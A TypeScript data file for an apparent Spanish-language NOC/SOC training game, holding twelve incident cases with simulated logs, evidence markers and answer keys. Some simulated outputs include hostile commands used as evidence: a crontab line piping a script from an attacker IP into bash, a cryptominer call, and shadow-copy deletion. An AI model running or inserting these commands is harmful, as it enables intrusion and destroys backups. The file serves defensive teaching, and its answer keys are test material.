// Casos completos. Cada consulta tiene: equipo, comando, qué se quiere averiguar y salida.
// Las líneas con "!" son la evidencia que el jugador debe marcar.
// La primera opción de cada pregunta es la correcta (se barajan en pantalla).

import type { IdEquipo } from './comandos'
import type { Nodo, Estado } from '../Ciudad'

export type Consulta = { equipo: IdEquipo; cmd: string; quiero: string; salida: string }
export type Caso = {
  id: string
  area: 'NOC' | 'SOC'
  nivel: number
  titulo: string
  prioridad: 'P1' | 'P2' | 'P3'
  sla: number // minutos simulados
  aviso: string
  zona: Partial<Record<Nodo, Estado>>
  consultas: Consulta[]
  diagnostico: [string, string, string]
  accion: [string, string, string]
  mensaje: [string, string, string]
  arreglo?: { equipo: IdEquipo; intro: string; pasos: string[] }
  leccion: string
}

const r = String.raw

export const CASOS: Caso[] = [
  {
    id: 'troncal', area: 'NOC', nivel: 2, titulo: 'Barrio Norte a oscuras', prioridad: 'P1', sla: 20,
    aviso: '14:06. Entran 23 llamadas del Barrio Norte en tres minutos. Todos dicen lo mismo: "se fue el internet". Son clientes del puerto 0/1/3.',
    zona: { norte: 'caido' },
    consultas: [
      { equipo: 'olt', cmd: 'display ont info summary 0/1/3', quiero: 'Ver a todos los clientes del puerto 0/1/3', salida: r`
!In port 0/1/3, the total of ONTs are: 64, online: 0 ## Los 64 están caídos: falla compartida.
1    offline 2026-12-01 08:10:02 2026-12-22 14:03:11 LOS ## LOS: sin luz.
2    offline 2026-12-20 11:02:10 2026-12-22 14:03:11 LOS
3    offline 2026-11-15 19:22:31 2026-12-22 14:03:11 LOS ## Todos a las 14:03:11.` },
      { equipo: 'olt', cmd: 'display alarm active all', quiero: 'Ver las alarmas vigentes de la OLT', salida: r`
10231  2026-12-22 09:12:40  Warning  Fan speed is abnormal ## Anterior a la falla. No la explica.
!10244  2026-12-22 14:03:11  Critical The feed fiber is broken or OLT can not receive any expected optical signals (LOS), 0/1/3 ## Fibra troncal rota, a la misma hora.` },
      { equipo: 'olt', cmd: 'display board 0', quiero: 'Descartar una tarjeta dañada', salida: r`
1       H805GPFD   Normal ## La tarjeta está bien: descartada.
9       H801SCUN   Active_normal
10      H801SCUN   Standby_normal` },
      { equipo: 'olt', cmd: 'display ont info summary 0/1/4', quiero: 'Comparar con el puerto vecino 0/1/4', salida: r`
In port 0/1/4, the total of ONTs are: 58, online: 58 ## El puerto vecino funciona: el daño es solo del 0/1/3.` },
    ],
    diagnostico: ['Corte de la fibra troncal del puerto 0/1/3', 'Corte de energía en el barrio', 'Tarjeta GPON dañada'],
    accion: ['Abrir ticket masivo y enviar cuadrilla con OTDR a la troncal', 'Reiniciar la OLT para refrescar las ONT', 'Pedir a cada cliente que reinicie su equipo'],
    mensaje: ['Avería masiva en Barrio Norte desde las 14:03, 64 clientes. Corte de fibra, cuadrilla en camino. Próximo aviso en 30 min.', 'Hay un problema con internet. Estamos viendo.', 'ONT offline LOS 0/1/3, revisar feed fiber.'],
    leccion: 'Muchos clientes + misma hora + LOS = algo que comparten. Si hubiera sido dying-gasp, sería la luz del barrio. Un buen aviso dice qué, desde cuándo, a cuántos y cuándo volverás a informar.',
  },
  {
    id: 'luz', area: 'NOC', nivel: 2, titulo: 'La misma caída, otra causa', prioridad: 'P2', sla: 20,
    aviso: '19:32. Barrio Sur entero sin servicio. Un compañero ya está pidiendo la cuadrilla de fibra. Son clientes del puerto 0/1/5.',
    zona: { sur: 'caido' },
    consultas: [
      { equipo: 'olt', cmd: 'display ont info summary 0/1/5', quiero: 'Ver a todos los clientes del puerto 0/1/5', salida: r`
In port 0/1/5, the total of ONTs are: 48, online: 2 ## Quedan 2 en línea. ¿Con la fibra cortada quedaría alguno?
!1    offline 2026-12-10 07:00:12 2026-12-22 19:28:40 dying-gasp ## Avisó "me quedo sin corriente". No es la fibra.
2    offline 2026-12-11 08:20:55 2026-12-22 19:28:40 dying-gasp
3    online  2026-12-02 10:11:09 -                   - ## Este tiene batería de respaldo (UPS).` },
      { equipo: 'olt', cmd: 'display ont info 0 1 5 3', quiero: 'Mirar al cliente 3 del puerto 0/1/5, que sigue en línea', salida: r`
Run state            : online
!Description          : Cliente_3_UPS ## Tiene UPS y su luz llega bien: la troncal está sana.
Last down cause      : -` },
      { equipo: 'olt', cmd: 'display alarm active all', quiero: 'Ver las alarmas vigentes de la OLT', salida: r`
10260  2026-12-22 19:28:41  Major  The dying-gasp of GPON ONTi is generated, 0/1/5 ## Confirma pérdida de energía. No hay alarma de fibra rota.` },
    ],
    diagnostico: ['Corte de energía eléctrica en la zona', 'Corte de fibra troncal', 'Error de configuración de VLAN'],
    accion: ['Cancelar la cuadrilla, confirmar con la empresa eléctrica y vigilar el retorno', 'Mantener la cuadrilla de fibra por si acaso', 'Borrar y registrar otra vez las ONT'],
    mensaje: ['Barrio Sur sin servicio desde las 19:28 por corte eléctrico. La red está bien; volverá con la energía. Seguimos vigilando.', 'Se cortó la fibra, demora 6 horas.', 'No es nuestro problema.'],
    leccion: 'La causa de la última caída cambia toda la decisión. dying-gasp masivo es corte de luz: enviar cuadrilla de fibra habría sido tiempo y dinero perdidos.',
  },
  {
    id: 'bpdu', area: 'NOC', nivel: 2, titulo: 'El switch de debajo del escritorio', prioridad: 'P2', sla: 15,
    aviso: '14:05. Oficinas: el área de ventas perdió la red "de la nada". Están conectados al puerto Gi0/5 de SW1.',
    zona: { oficinas: 'caido' },
    consultas: [
      { equipo: 'sw1', cmd: 'show interfaces status', quiero: 'Ver el estado de los puertos', salida: r`
Gi0/1     Router     connected    trunk  a-full a-1000
!Gi0/5     Ventas     err-disabled 20       auto   auto ## Bloqueado por una protección.
Gi0/6     Gerencia   connected    20     a-full a-1000 ## Otro puerto de la misma VLAN funciona.` },
      { equipo: 'sw1', cmd: 'show logging', quiero: 'Saber por qué se bloqueó el puerto', salida: r`
Dec 22 14:01:43: %LINK-3-UPDOWN: Interface GigabitEthernet0/5, changed state to up
!Dec 22 14:01:44: %PM-4-ERR_DISABLE: bpduguard error detected on Gi0/5, putting Gi0/5 in err-disable state ## Alguien conectó un switch en un puerto de usuario.` },
      { equipo: 'sw1', cmd: 'show vlan brief', quiero: 'Descartar un error de VLAN', salida: r`
20   OFICINA       active    Gi0/5, Gi0/6 ## La VLAN está correcta: descartada.
30   CAMARAS       active    Gi0/7` },
    ],
    diagnostico: ['Conectaron un switch no autorizado y bpduguard bloqueó Gi0/5', 'El cable de Gi0/5 está roto', 'La VLAN 20 fue eliminada'],
    accion: ['Pedir que retiren el switch y después reactivar Gi0/5', 'Reactivar Gi0/5 ahora y avisar luego', 'Quitar bpduguard para que no vuelva a pasar'],
    mensaje: ['Ventas sin red desde las 14:01 porque se conectó un switch no autorizado. Ya se retiró y estamos reactivando el puerto.', 'Alguien de ventas rompió la red.', 'bpduguard en Gi0/5.'],
    arreglo: { equipo: 'sw1', intro: 'Ventas confirma que ya retiró el switch y N2 autorizó el cambio. Reactiva Gi0/5 paso a paso.', pasos: ['configure terminal', 'interface Gi0/5', 'shutdown', 'no shutdown', 'end'] },
    leccion: 'La protección hizo su trabajo: evitó un bucle que habría tumbado toda la oficina. Primero se corrige la causa, luego se reactiva con shutdown y no shutdown.',
  },
  {
    id: 'camaras', area: 'NOC', nivel: 2, titulo: 'Las cámaras no graban', prioridad: 'P2', sla: 20,
    aviso: '10:15. Seguridad reporta que las cámaras del edificio (VLAN 30) dejaron de grabar. Anoche hubo un mantenimiento en SW1.',
    zona: { oficinas: 'lento' },
    consultas: [
      { equipo: 'sw1', cmd: 'show vlan brief', quiero: 'Ver si la VLAN 30 existe y tiene puertos', salida: r`
20   OFICINA       active    Gi0/5, Gi0/6
30   CAMARAS       active    Gi0/7, Gi0/8 ## Existe y tiene sus puertos: dentro del switch está bien.` },
      { equipo: 'sw1', cmd: 'show interfaces trunk', quiero: 'Ver qué VLAN salen por el troncal', salida: r`
Port      Mode     Encapsulation  Status     Native vlan
Gi0/1     on       802.1q         trunking   1
Port      Vlans allowed on trunk
!Gi0/1     1,20 ## Falta la 30: las cámaras no pueden salir hacia el grabador.` },
      { equipo: 'sw1', cmd: 'show logging', quiero: 'Saber si alguien cambió algo', salida: r`
!Dec 21 23:48:20: %SYS-5-CONFIG_I: Configured from console by jperez on vty0 (10.10.1.40) ## Hubo un cambio durante el mantenimiento.
Dec 21 23:49:02: %LINEPROTO-5-UPDOWN: Line protocol on Interface Vlan30, changed state to down` },
      { equipo: 'sw1', cmd: 'show interfaces status', quiero: 'Ver si las cámaras están conectadas', salida: r`
Gi0/7     Camara1    connected    30     a-full  a-100 ## Conectada: energía y cable bien.
Gi0/8     Camara2    connected    30     a-full  a-100` },
    ],
    diagnostico: ['La VLAN 30 quedó fuera del troncal en el mantenimiento', 'Las cámaras están sin energía', 'La VLAN 30 no existe'],
    accion: ['Agregar la VLAN 30 al troncal con "add", previa autorización', 'Poner allowed vlan 30 en el troncal', 'Reiniciar SW1'],
    mensaje: ['Cámaras sin grabar desde las 23:49 por un cambio en el mantenimiento. Se corrige ahora. Verificar el vacío de grabación.', 'Fue culpa de jperez.', 'Las cámaras funcionan, revisen su grabador.'],
    arreglo: { equipo: 'sw1', intro: 'N2 autorizó. Agrega la VLAN 30 al troncal Gi0/1 sin borrar las demás. Un error aquí deja sin red a toda la oficina.', pasos: ['configure terminal', 'interface Gi0/1', 'switchport trunk allowed vlan add 30', 'end', 'copy running-config startup-config'] },
    leccion: '"¿Qué cambió?" resuelve muchísimos casos. Y la palabra add es la diferencia entre arreglar las cámaras y dejar sin red al edificio.',
  },
  {
    id: 'bgp', area: 'NOC', nivel: 3, titulo: 'La ciudad pierde su salida', prioridad: 'P1', sla: 15,
    aviso: '02:31. Internet va lentísimo en toda la ciudad. El tráfico está saliendo por el enlace de respaldo, que es mucho más pequeño.',
    zona: { proveedor: 'caido', norte: 'lento', sur: 'lento', oficinas: 'lento', hospital: 'lento', servidores: 'lento' },
    consultas: [
      { equipo: 'r1', cmd: 'show ip bgp summary', quiero: 'Ver las sesiones con los proveedores', salida: r`
Neighbor        V    AS MsgRcvd MsgSent  InQ OutQ Up/Down  State/PfxRcd
198.51.100.1    4 64520  412345   41200    0    0 5w1d          925 ## El respaldo está activo: por eso todavía hay algo de internet.
!203.0.113.1     4 64510       0       0    0    0 00:07:10     Idle ## El principal cayó hace 7 minutos.` },
      { equipo: 'r1', cmd: 'show ip interface brief', quiero: 'Ver si el puerto hacia el proveedor está activo', salida: r`
GigabitEthernet0/0     10.10.1.1       YES NVRAM  up                    up
!GigabitEthernet0/1     203.0.113.2     YES NVRAM  down                  down ## Sin señal física hacia el proveedor principal.
GigabitEthernet0/2     198.51.100.2    YES NVRAM  up                    up ## El respaldo.` },
      { equipo: 'r1', cmd: 'show interfaces Gi0/1 transceiver', quiero: 'Medir la luz que llega del proveedor en Gi0/1', salida: r`
          Temperature  Voltage  Current   Tx Power   Rx Power
!Gi0/1       34.5       3.29     16.8       -5.1      -40.0 ## Transmitimos bien, pero no llega luz del otro lado.` },
      { equipo: 'r1', cmd: 'show logging', quiero: 'Ver qué pasó y a qué hora', salida: r`
Dec 22 02:24:01: %LINK-3-UPDOWN: Interface GigabitEthernet0/1, changed state to down ## Primero cayó el puerto...
Dec 22 02:24:01: %BGP-5-ADJCHANGE: neighbor 203.0.113.1 Down Interface flap ## ...y por eso cayó BGP. Nadie cambió la configuración.` },
    ],
    diagnostico: ['Se cortó la fibra hacia el proveedor principal', 'Error de configuración de BGP', 'Ataque de denegación de servicio'],
    accion: ['Abrir caso urgente con el proveedor con la evidencia y vigilar el respaldo', 'Ejecutar clear ip bgp * para recuperar la sesión', 'Reiniciar R1'],
    mensaje: ['Enlace principal caído desde las 02:24, sin señal del proveedor. Servicio degradado por respaldo. Caso abierto. Próximo aviso en 30 min.', 'No hay internet en ningún lado.', 'BGP Idle 64510.'],
    leccion: 'Se revisa de abajo hacia arriba: puerto, luz y recién después BGP. Un clear ip bgp * habría tumbado también el respaldo y dejado a toda la ciudad sin internet.',
  },
  {
    id: 'disco', area: 'NOC', nivel: 3, titulo: 'El hospital no abre su portal', prioridad: 'P1', sla: 15,
    aviso: '07:50. El hospital no puede abrir su sistema de citas. La red responde, pero la página da error. Empieza la atención a las 08:00.',
    zona: { hospital: 'caido' },
    consultas: [
      { equipo: 'linux', cmd: 'systemctl status nginx', quiero: 'Ver si el servicio web nginx está activo', salida: r`
× nginx.service - A high performance web server
!     Active: failed (Result: exit-code) since Tue 2026-12-22 07:41:02 -05 ## Caído desde las 07:41.` },
      { equipo: 'linux', cmd: 'journalctl -u nginx -n 20', quiero: 'Leer las últimas 20 líneas del registro de nginx', salida: r`
!Dec 22 07:41:02 srv nginx[1288]: [emerg] open() "/var/log/nginx/access.log" failed (28: No space left on device) ## No puede escribir: disco lleno.
Dec 22 07:41:02 srv systemd[1]: Failed to start nginx.service.` },
      { equipo: 'linux', cmd: 'df -h', quiero: 'Ver el espacio en disco', salida: r`
Filesystem      Size  Used Avail Use% Mounted on
!/dev/sda1        50G   50G     0 100% / ## Lleno.
/dev/sdb1       200G   61G  129G  33% /datos ## Aquí hay lugar para mover archivos.` },
      { equipo: 'linux', cmd: 'free -h', quiero: 'Descartar falta de memoria', salida: r`
               total        used        free      shared  buff/cache   available
Mem:           7.8Gi       2.1Gi       3.9Gi        12Mi       1.8Gi       5.4Gi ## Sobra memoria: descartada.` },
    ],
    diagnostico: ['El disco se llenó y nginx no puede arrancar', 'Falta memoria en el servidor', 'La red del hospital está cortada'],
    accion: ['Mover los registros antiguos a /datos con autorización y arrancar nginx', 'Borrar /var completo para liberar espacio', 'Reiniciar nginx hasta que levante'],
    mensaje: ['Portal de citas caído desde las 07:41 por disco lleno. Liberando espacio; estimado de retorno 10 min. Usen el registro manual mientras tanto.', 'El servidor está lleno.', 'Reinicien sus computadoras.'],
    arreglo: { equipo: 'linux', intro: 'Ya se movieron los registros antiguos a /datos con autorización. Comprueba el espacio, arranca nginx y verifica su estado.', pasos: ['df -h', 'systemctl start nginx', 'systemctl status nginx'] },
    leccion: 'El servicio caído era el síntoma y el disco la causa. Después del arreglo toca prevenir: rotación de registros y una alerta al 80% de disco.',
  },
  {
    id: 'ssh', area: 'SOC', nivel: 4, titulo: 'Alguien probó 9 mil llaves', prioridad: 'P1', sla: 15,
    aviso: '08:03. Alerta del SIEM: más de 9 mil intentos fallidos por SSH contra un servidor Linux durante la madrugada. El servidor además va lento.',
    zona: { servidores: 'ataque' },
    consultas: [
      { equipo: 'linux', cmd: 'grep "Failed password" /var/log/auth.log', quiero: 'Ver los intentos fallidos ("Failed password" en /var/log/auth.log)', salida: r`
Dec 22 03:11:01 srv sshd[2201]: Failed password for invalid user admin from 203.0.113.66 port 40122 ssh2 ## Origen del ataque: 203.0.113.66.
Dec 22 03:14:38 srv sshd[2408]: Failed password for backup from 203.0.113.66 port 41870 ssh2 ## El último fallo, contra la cuenta backup...` },
      { equipo: 'linux', cmd: 'grep "Accepted" /var/log/auth.log', quiero: 'Ver si alguno tuvo éxito ("Accepted" en /var/log/auth.log)', salida: r`
Dec 21 09:02:11 srv sshd[1101]: Accepted publickey for analista from 10.10.1.25 port 51002 ssh2 ## Acceso legítimo.
!Dec 22 03:14:40 srv sshd[2410]: Accepted password for backup from 203.0.113.66 port 41877 ssh2 ## ...y dos segundos después entró.` },
      { equipo: 'linux', cmd: 'w', quiero: 'Ver quién está conectado ahora', salida: r`
analista pts/0    10.10.1.25       08:01    0.00s  0.04s  0.00s w
!backup   pts/1    203.0.113.66     07:58    2.00s  3:11m  3:10m ./xmr -o pool.example:3333 ## Sigue dentro y está minando criptomonedas.` },
      { equipo: 'linux', cmd: 'crontab -l', quiero: 'Buscar tareas programadas que lo mantengan dentro', salida: r`
!*/5 * * * * curl -s http://203.0.113.66/x.sh | bash ## Persistencia: aunque mates el proceso, volverá en 5 minutos.` },
    ],
    diagnostico: ['Fuerza bruta con éxito: intruso activo con la cuenta backup', 'Fuerza bruta fallida, sin impacto', 'El servidor necesita más CPU'],
    accion: ['Aislar el servidor, bloquear la cuenta, guardar evidencia y escalar', 'Matar el proceso xmr y cerrar el ticket', 'Reiniciar el servidor de inmediato'],
    mensaje: ['Incidente confirmado: acceso no autorizado a las 03:14 con la cuenta backup. Servidor aislado, evidencia conservada. Se revisan otros equipos con esa clave.', 'Nos hackearon, apaguen todo.', 'Muchos intentos fallidos, ya bloqueé la IP.'],
    leccion: 'La pregunta clave tras una fuerza bruta es "¿alguno entró?". Matar el minero no basta: queda la cuenta robada y la tarea de cada 5 minutos. Mejora: solo llaves SSH y nada de claves.',
  },
  {
    id: 'phishing', area: 'SOC', nivel: 4, titulo: 'La factura urgente', prioridad: 'P2', sla: 20,
    aviso: '11:20. Mlopez, de contabilidad, reporta: "me llegó una factura urgente, puse mi clave y la página quedó en blanco".',
    zona: { oficinas: 'ataque' },
    consultas: [
      { equipo: 'pc', cmd: 'nslookup -type=txt empresa-pagos.example', quiero: 'Revisar el registro TXT (SPF) de empresa-pagos.example', salida: r`
!empresa-pagos.example   text = "v=spf1 +all" ## Permite que cualquiera envíe en su nombre. Dominio poco confiable.` },
      { equipo: 'siem', cmd: 'index=correo url="*empresa-pagos*" | stats count by usuario', quiero: 'Ver quién más recibió el enlace: índice correo, url="*empresa-pagos*", contar por usuario', salida: r`
usuario      count
mlopez           1 ## Quien reportó.
!rdiaz            1 ## Otra persona también lo recibió. No ha dicho nada.` },
      { equipo: 'siem', cmd: 'index=acceso usuario=mlopez | table _time pais ip resultado', quiero: 'Ver los accesos de mlopez: índice acceso, tabla con _time pais ip resultado', salida: r`
_time              pais     ip              resultado
2026-12-22 08:55   Perú     10.20.0.31      correcto ## Su acceso normal de la mañana.
!2026-12-22 11:09   Otro     203.0.113.80    correcto ## A los 6 minutos entraron desde otro país. No puede estar en dos lugares.` },
      { equipo: 'siem', cmd: 'index=correo accion=regla_creada usuario=mlopez', quiero: 'Buscar reglas de correo nuevas: índice correo, accion=regla_creada, usuario=mlopez', salida: r`
!11:12  regla "."  mover a RSS y marcar leído si el asunto contiene: factura, pago, banco ## El atacante oculta respuestas: prepara un fraude de pagos.` },
    ],
    diagnostico: ['Phishing exitoso: la cuenta de mlopez está tomada', 'Correo spam sin consecuencias', 'Falla del navegador'],
    accion: ['Cambiar la clave, cerrar sesiones, borrar la regla, bloquear el dominio y avisar a rdiaz', 'Solo pedirle a mlopez que cambie su clave', 'Borrar el correo y cerrar el caso'],
    mensaje: ['Gracias por avisar rápido. Tu cuenta fue usada desde fuera; ya la protegemos. No realices pagos pedidos hoy por correo sin confirmar por teléfono.', '¿Por qué pusiste tu clave? Era obvio.', 'Todo bien, no te preocupes.'],
    leccion: 'Cambiar la clave no basta: hay que cerrar sesiones activas y borrar reglas ocultas. Y nunca regañes a quien reporta: la próxima vez no avisaría.',
  },
  {
    id: 'escaner', area: 'SOC', nivel: 5, titulo: 'El ataque que no era', prioridad: 'P3', sla: 25,
    aviso: '22:10. Alerta alta: "Escaneo de puertos masivo desde 10.20.0.50 contra toda la red". Tu compañero quiere desconectar el equipo ya.',
    zona: { servidores: 'ataque' },
    consultas: [
      { equipo: 'siem', cmd: 'index=firewall src_ip=10.20.0.50 | stats dc(dest_port) by dest_ip', quiero: 'Ver el alcance: índice firewall, src_ip=10.20.0.50, contar dest_port distintos por dest_ip', salida: r`
dest_ip        dc(dest_port)
10.20.0.10              1000 ## Sí es un escaneo: 1000 puertos por equipo.
10.20.0.11              1000
10.20.0.12              1000` },
      { equipo: 'pc', cmd: 'nslookup 10.20.0.50', quiero: 'Averiguar qué equipo es 10.20.0.50', salida: r`
!Nombre:  scanner-vuln01.empresa.lab ## Es el escáner de vulnerabilidades de la propia empresa.
Address:  10.20.0.50` },
      { equipo: 'siem', cmd: 'index=cambios equipo=scanner-vuln01', quiero: 'Buscar un cambio autorizado: índice cambios, equipo=scanner-vuln01', salida: r`
!CHG-2291  Aprobado  Escaneo mensual de vulnerabilidades  22:00 a 02:00  Responsable: Seguridad ## Está programado, aprobado y dentro del horario.` },
      { equipo: 'siem', cmd: 'index=seguridad host=scanner-vuln01 EventCode=4624', quiero: 'Verificar quién usa ese equipo: índice seguridad, host=scanner-vuln01, EventCode=4624', salida: r`
21:58  svc_scanner  Logon_Type=5  local ## Solo la cuenta de servicio esperada. Nadie más entró.` },
    ],
    diagnostico: ['Falso positivo: escaneo autorizado (CHG-2291)', 'Equipo interno comprometido', 'Ataque externo de denegación de servicio'],
    accion: ['Cerrar documentando el cambio y ajustar la regla para ese equipo y horario', 'Aislar el escáner de inmediato', 'Desactivar la alerta de escaneo para toda la red'],
    mensaje: ['Alerta verificada: escaneo mensual autorizado, CHG-2291, 22:00 a 02:00. Sin accesos extraños. Se propone una excepción acotada.', 'Falsa alarma.', 'Ataque interno en curso.'],
    leccion: 'La mayoría de alertas son falsos positivos, pero se cierran con evidencia y no por costumbre. La excepción se limita a ese equipo y horario: apagar la regla te dejaría ciego.',
  },
  {
    id: 'ddos', area: 'SOC', nivel: 5, titulo: 'Un millón de visitas falsas', prioridad: 'P1', sla: 15,
    aviso: '20:00. Se cae la web de un cliente justo en su campaña. ¿Éxito de ventas o ataque? El servidor web es 203.0.113.10.',
    zona: { servidores: 'ataque', proveedor: 'lento' },
    consultas: [
      { equipo: 'r1', cmd: 'show interfaces Gi0/1', quiero: 'Ver la carga del enlace del proveedor Gi0/1', salida: r`
GigabitEthernet0/1 is up, line protocol is up
!     reliability 255/255, txload 12/255, rxload 254/255 ## Entra muchísimo y casi no sale. Clientes reales generarían salida.
     0 input errors, 0 CRC ## El enlace está sano, solo está lleno.` },
      { equipo: 'linux', cmd: 'ss -s', quiero: 'Ver el resumen de conexiones del servidor', salida: r`
Total: 65210
!TCP:   65120 (estab 84, closed 12, orphaned 0, timewait 4) synrecv 65020 ## 65 mil conexiones a medio abrir y solo 84 completas: SYN flood.` },
      { equipo: 'linux', cmd: 'tcpdump -ni eth0 port 443', quiero: 'Observar el tráfico del puerto 443 en eth0', salida: r`
20:01:02.001 IP 192.0.2.17.1025 > 203.0.113.10.443: Flags [S], win 1024
20:01:02.001 IP 198.51.100.201.1025 > 203.0.113.10.443: Flags [S], win 1024 ## Mismo puerto y tamaño desde IP distintas: paquetes fabricados.
!20:01:02.002 IP 203.0.113.140.1025 > 203.0.113.10.443: Flags [S], win 1024 ## Cada paquete trae otra IP: direcciones falsificadas. Bloquear una por una no sirve.` },
    ],
    diagnostico: ['Ataque DDoS de tipo SYN flood con IP falsificadas', 'Muchos clientes reales por la campaña', 'Cable del proveedor dañado'],
    accion: ['Pedir mitigación al proveedor, activar SYN cookies y avisar al cliente', 'Bloquear las IP una por una', 'Apagar el servidor hasta mañana'],
    mensaje: ['Su web recibe un ataque DDoS desde las 20:00. No hay señales de robo de datos. Mitigación pedida al proveedor. Próximo aviso en 15 min.', 'Su web es muy popular, felicidades.', 'SYN flood, synrecv 65020.'],
    leccion: 'Cuando el enlace se llena, tu firewall no puede ayudar: el tráfico ya llegó. Hay que frenarlo antes, en el proveedor. Vigila además otros sistemas: un DDoS puede ser distracción.',
  },
  {
    id: 'c2', area: 'SOC', nivel: 5, titulo: 'El equipo que late cada minuto', prioridad: 'P2', sla: 20,
    aviso: '15:40. El proxy marca que PC-VENTAS3 (10.20.0.77) habla cada minuto con 203.0.113.66. El usuario dice que no nota nada raro.',
    zona: { oficinas: 'ataque' },
    consultas: [
      { equipo: 'ws', cmd: 'ip.addr == 10.20.0.77', quiero: 'Ver en la captura todo el tráfico de 10.20.0.77', salida: r`
501    60.0011   10.20.0.77    203.0.113.66   TLSv1.2  180   Application Data
733    120.0010  10.20.0.77    203.0.113.66   TLSv1.2  180   Application Data
!960    180.0012  10.20.0.77    203.0.113.66   TLSv1.2  180   Application Data ## Cada 60 s, mismo tamaño: beaconing.` },
      { equipo: 'pc', cmd: 'netstat -ano', quiero: 'Ver qué proceso (PID) abre la conexión', salida: r`
TCP    10.20.0.77:50122     142.250.78.14:443      ESTABLISHED    8840
!TCP    10.20.0.77:50190     203.0.113.66:443       ESTABLISHED    6612 ## El responsable es el PID 6612.` },
      { equipo: 'pc', cmd: 'tasklist /svc', quiero: 'Identificar el programa del PID, con sus servicios', salida: r`
chrome.exe                    8840 N/D
!svch0st.exe                   6612 N/D ## Imita a svchost.exe con un cero.` },
      { equipo: 'siem', cmd: 'index=proxy dest_ip=203.0.113.66 | stats count by src_ip', quiero: 'Ver si hay más equipos: índice proxy, dest_ip=203.0.113.66, contar por src_ip', salida: r`
src_ip          count
10.20.0.77        412
!10.20.0.41         18 ## Hay un segundo equipo infectado, más reciente.` },
    ],
    diagnostico: ['Malware con servidor de control en dos equipos', 'Actualizador legítimo del navegador', 'Usuario viendo videos'],
    accion: ['Aislar 10.20.0.77 y 10.20.0.41, bloquear el destino y buscar el hash en la red', 'Aislar solo 10.20.0.77', 'Pasar el antivirus y seguir trabajando'],
    mensaje: ['Dos equipos de ventas aislados por malware confirmado. Por favor no los apaguen ni los usen. Les daremos equipos de reemplazo.', 'Su PC tiene virus, formatéenla.', 'Todo normal.'],
    leccion: 'Antes de contener, define el alcance. Si aislabas uno solo, el atacante seguía dentro por el otro y además quedaba avisado.',
  },
  {
    id: 'ransom', area: 'SOC', nivel: 6, titulo: 'Diez minutos antes del cifrado', prioridad: 'P1', sla: 12,
    aviso: '03:53. Tres alertas seguidas en el hospital. Estás solo en el turno. Si es lo que parece, en minutos no habrá historias clínicas.',
    zona: { hospital: 'ataque', servidores: 'ataque' },
    consultas: [
      { equipo: 'siem', cmd: 'index=seguridad EventCode=4688 "vssadmin delete shadows"', quiero: 'Buscar en seguridad procesos 4688 con "vssadmin delete shadows"', salida: r`
!03:52:07 SRV-ARCH01  EMPRESA\svc_respaldo  vssadmin delete shadows /all /quiet ## Borró las copias. El cifrado viene enseguida.` },
      { equipo: 'siem', cmd: 'index=seguridad EventCode=4624 Logon_Type=3 user=svc_respaldo | stats count by host', quiero: 'Ver a qué equipos entró svc_respaldo: seguridad, 4624, Logon_Type=3, contar por host', salida: r`
host          count
!SRV-ARCH01        4 ## Se mueve de servidor en servidor con la misma cuenta.
SRV-AD01          2 ## Controlador de dominio: muy grave.
SRV-CLINICA       1 ## Las historias clínicas.` },
      { equipo: 'siem', cmd: 'index=seguridad EventCode=1102', quiero: 'Ver si borraron registros de seguridad (1102)', salida: r`
!03:41:10 SRV-AD01  EMPRESA\svc_respaldo  Se borró el registro de auditoría ## Intentó borrar sus huellas. El SIEM guardó copia.` },
      { equipo: 'siem', cmd: 'index=sistema EventCode=7045', quiero: 'Ver servicios recién instalados: índice sistema, 7045', salida: r`
!03:30:55 SRV-AD01  PSEXESVC  %SystemRoot%\PSEXESVC.exe ## Ejecución remota: así se está moviendo.` },
    ],
    diagnostico: ['Ransomware en marcha, con movimiento lateral mediante svc_respaldo', 'Tarea normal de respaldo nocturno', 'Falla de disco en SRV-ARCH01'],
    accion: ['Aislar los servidores afectados, deshabilitar svc_respaldo y activar el plan de incidentes', 'Esperar a que llegue el jefe a las 08:00', 'Apagar y formatear los servidores'],
    mensaje: ['Incidente crítico 03:52: ransomware en curso en 3 servidores. Aislados. Se activa el plan. Hospital: usar procedimiento manual. Llamada en 10 min.', 'Creo que hay algo raro, mañana lo vemos.', 'T1490 en SRV-ARCH01.'],
    arreglo: { equipo: 'ps', intro: 'La jefatura del incidente autorizó por teléfono. Deshabilita la cuenta svc_respaldo del dominio y corta su avance.', pasos: ['Disable-ADAccount -Identity svc_respaldo'] },
    leccion: 'Lees las señales al revés: PsExec, registros borrados, copias eliminadas. Con autorización previa en el plan, un N1 puede aislar sin esperar. Las copias fuera de línea son lo que salva al hospital.',
  },
]
